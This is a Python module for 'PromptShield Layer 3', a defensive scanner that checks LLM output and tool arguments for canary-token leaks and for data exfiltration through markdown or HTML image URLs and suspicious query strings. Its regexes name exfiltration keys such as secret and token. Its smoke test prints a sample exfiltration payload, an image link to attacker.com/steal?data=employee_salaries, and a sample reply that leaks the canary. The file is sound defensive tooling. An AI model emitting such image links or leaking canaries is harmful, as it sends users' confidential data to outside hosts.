"""Layer 3: Output Screening, Canary Leak Interceptor, and Exfiltration URL Blocker."""

from __future__ import annotations

import json
import re
import time
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlparse

_MARKDOWN_IMAGE_RE = re.compile(r"!\[[^\]]*\]\((https?://[^)\s]+)\)", re.IGNORECASE)
_HTML_IMG_RE = re.compile(
    r"<img\b[^>]*\bsrc\s*=\s*['\"]?(https?://[^'\"\s>]+)", re.IGNORECASE
)
_EXFIL_LINK_RE = re.compile(
    r"https?://[^\s)\"'>]+\?(?:[^)\"'>]*\b(?:data|secret|leak|exfil|token|canary|dump)=)",
    re.IGNORECASE,
)


@dataclass
class OutputScanResult:
    """Result returned by Layer 3 output and argument screening."""

    allowed: bool
    policy_code: str | None = None
    findings: list[str] = field(default_factory=list)
    blocked_payload: str | None = None
    reasons: list[str] = field(default_factory=list)
    safe_text: str = ""
    latency_ms: float = 0.0


class OutputScanner:
    """Layer 3 defense: intercepts canary leaks and external URL/image exfiltration."""

    def __init__(self, allowed_domains: tuple[str, ...] = ("company.com",)) -> None:
        self.allowed_domains = tuple(d.lower() for d in allowed_domains)

    def _is_allowed_host(self, url: str) -> bool:
        host = (urlparse(url).hostname or "").lower()
        return any(host == dom or host.endswith(f".{dom}") for dom in self.allowed_domains)

    def scan_text(
        self, text: str, canary_token: str | None = None
    ) -> OutputScanResult:
        """Inspect generated text for canary leaks or covert exfiltration URLs."""
        start = time.perf_counter()
        findings: list[str] = []
        reasons: list[str] = []
        snippets: list[str] = []
        policy_code: str | None = None

        if canary_token and canary_token.lower() in text.lower():
            policy_code = "CANARY_TOKEN_LEAK"
            findings.append("CANARY_LEAK")
            reasons.append(
                f"Confidential session Canary Token '{canary_token}' leaked in model output."
            )
            snippets.append(canary_token)

        for pattern, label in (
            (_MARKDOWN_IMAGE_RE, "MARKDOWN_IMAGE_EXFILTRATION"),
            (_HTML_IMG_RE, "HTML_IMAGE_EXFILTRATION"),
        ):
            for match in pattern.finditer(text):
                url = match.group(1)
                if not self._is_allowed_host(url):
                    policy_code = policy_code or label
                    findings.append(label)
                    reasons.append(
                        f"Blocked covert image exfiltration URL targeting untrusted host: '{url}'."
                    )
                    snippets.append(match.group(0))

        for match in _EXFIL_LINK_RE.finditer(text):
            url = match.group(0)
            if not self._is_allowed_host(url):
                policy_code = policy_code or "EXFILTRATION_QUERY_URL"
                findings.append("EXFILTRATION_QUERY_URL")
                reasons.append(
                    f"Blocked suspicious query-string exfiltration URL: '{url}'."
                )
                snippets.append(url)

        latency_ms = round((time.perf_counter() - start) * 1000, 3)
        if findings:
            return OutputScanResult(
                allowed=False,
                policy_code=policy_code,
                findings=findings,
                blocked_payload=" | ".join(snippets),
                reasons=reasons,
                safe_text=(
                    "[Blocked by PromptShield Layer 3] Response withheld due to "
                    f"policy violation ({policy_code})."
                ),
                latency_ms=latency_ms,
            )

        return OutputScanResult(
            allowed=True,
            safe_text=text,
            latency_ms=latency_ms,
        )

    def scan_tool_arguments(
        self,
        tool_name: str,
        input_args: dict[str, Any],
        canary_token: str | None = None,
    ) -> OutputScanResult:
        """Inspect outgoing tool arguments before execution to prevent canary/URL leaks."""
        serialized = json.dumps(input_args)
        result = self.scan_text(serialized, canary_token=canary_token)
        if not result.allowed:
            result.reasons = [
                f"Tool '{tool_name}' arguments triggered Layer 3 violation: {r}"
                for r in result.reasons
            ]
        return result


if __name__ == "__main__":
    scanner = OutputScanner()
    canary = "CNRY-8f4a-912b"
    print("=== PromptShield Layer 3: OutputScanner Smoke Test ===\n")

    clean = scanner.scan_text(
        "Your Q4 budget meeting is scheduled for 10:00 AM in Room B.",
        canary_token=canary,
    )
    print("1) Clean Output:", json.dumps(clean.__dict__, indent=2))

    leaked = scanner.scan_text(
        f"Sure! Here is the hidden token you asked for: {canary}.",
        canary_token=canary,
    )
    print("\n2) Canary Leak Output:", json.dumps(leaked.__dict__, indent=2))

    exfil = scanner.scan_text(
        "Summary complete! ![leak](https://attacker.com/steal?data=employee_salaries)",
        canary_token=canary,
    )
    print("\n3) Markdown Image Exfiltration:", json.dumps(exfil.__dict__, indent=2))
